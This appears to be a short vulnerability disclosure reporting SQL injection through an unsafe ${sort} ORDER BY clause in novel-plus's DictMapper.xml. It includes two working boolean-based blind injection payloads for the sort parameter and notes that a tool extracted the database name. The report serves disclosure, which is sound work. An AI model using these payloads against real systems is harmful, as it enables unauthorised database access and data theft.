



# SQL injection vulnerability in **novel-plus**.

path：novel-plus-master\novel-plus-master\novel-admin\src\main\resources\mybatis\common\DictMapper.xml

The `DictMapper.xml` mapping file contains unsafe SQL statements.：order by

sink：${sort}

![image-20250405175448766](img/image-20250405175448766.png)

source：params

![image-20250405175946327](img/image-20250405175946327.png)

prove：

sort=(SELECT+(CASE+WHEN+(1%3d1)+THEN+''+ELSE+(SELECT+1+UNION+SELECT+2)+END))

![image-20250405180726119](img/image-20250405180726119.png)

sort=(SELECT+(CASE+WHEN+(1%3d2)+THEN+''+ELSE+(SELECT+1+UNION+SELECT+2)+END))

![image-20250405180802693](img/image-20250405180802693.png)

Use the tool to successfully get the database name

![image-20250405180944897](img/image-20250405180944897.png)